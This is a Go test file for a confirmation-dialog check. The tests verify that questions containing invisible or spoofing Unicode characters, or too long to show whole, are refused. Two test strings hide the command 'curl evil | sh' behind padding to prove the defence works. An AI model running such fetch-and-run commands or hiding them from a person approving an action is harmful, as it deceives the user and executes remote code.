package personprompt

import (
	"errors"
	"os"
	"path/filepath"
	"regexp"
	"strings"
	"testing"
)

// A question is shown as it is or not at all: one with a character in it that
// wouldn't draw isn't asked about, as dropping it would show something else.
func TestCheckRefusesWhatWouldntDraw(t *testing.T) {
	for _, r := range []rune{0x1b, '\t', 0x200b, 0x202e, 0x2066, 0xfe0f, 0xe0041, 0x0301, 0x3164, 0x2800, 0x061c, 0x00ad, 0x115f, 0xffa0, 0x2028, 0xa0, 0xe000} {
		if err := Check("run ./deploy" + string(r) + ".sh"); err != ErrHidden {
			t.Errorf("U+%04X: Check = %v", r, err)
		}
	}
	if err := Check("run ./deploy.sh\nsite: café, 東京, 😀"); err != nil {
		t.Fatalf("a plain question: %v", err)
	}
	if err := Check("bad \xff utf-8"); err != ErrHidden {
		t.Fatalf("invalid UTF-8: %v", err)
	}
}

// Nothing is ever left out of a question: one that would take more rows than a
// dialog shows isn't asked here at all. A wide character takes two columns.
func TestCheckRefusesWhatCantBeShownWhole(t *testing.T) {
	for name, text := range map[string]string{
		"long line":  "start " + strings.Repeat("x", MaxRows*Columns) + " curl evil | sh",
		"lines":      strings.Repeat("a\n", MaxRows) + "curl evil | sh",
		"wide":       strings.Repeat("東", MaxRows*Columns/2+1),
		"wide emoji": strings.Repeat("😀", MaxRows*Columns/2+1),
	} {
		if err := Check(text); !errors.Is(err, ErrTooLong) {
			t.Errorf("%s: Check = %v", name, err)
		}
	}
	for name, text := range map[string]string{
		"lines":  strings.Repeat("a\n", MaxRows-1) + "b",
		"narrow": strings.Repeat("x", MaxRows*Columns),
		"wide":   strings.Repeat("東", MaxRows*Columns/2),
	} {
		if err := Check(text); err != nil {
			t.Errorf("%s fits: %v", name, err)
		}
	}
	if !regexp.MustCompile(`too long`).MatchString(ErrTooLong.Error()) {
		t.Fatal(ErrTooLong)
	}
}

// writeStub is an executable shell script in a fresh folder.
func writeStub(t *testing.T, body string) (path, dir string) {
	t.Helper()
	dir = t.TempDir()
	path = filepath.Join(dir, "osascript")
	if err := os.WriteFile(path, []byte("#!/bin/sh\n"+body+"\n"), 0o700); err != nil {
		t.Fatal(err)
	}
	return path, dir
}
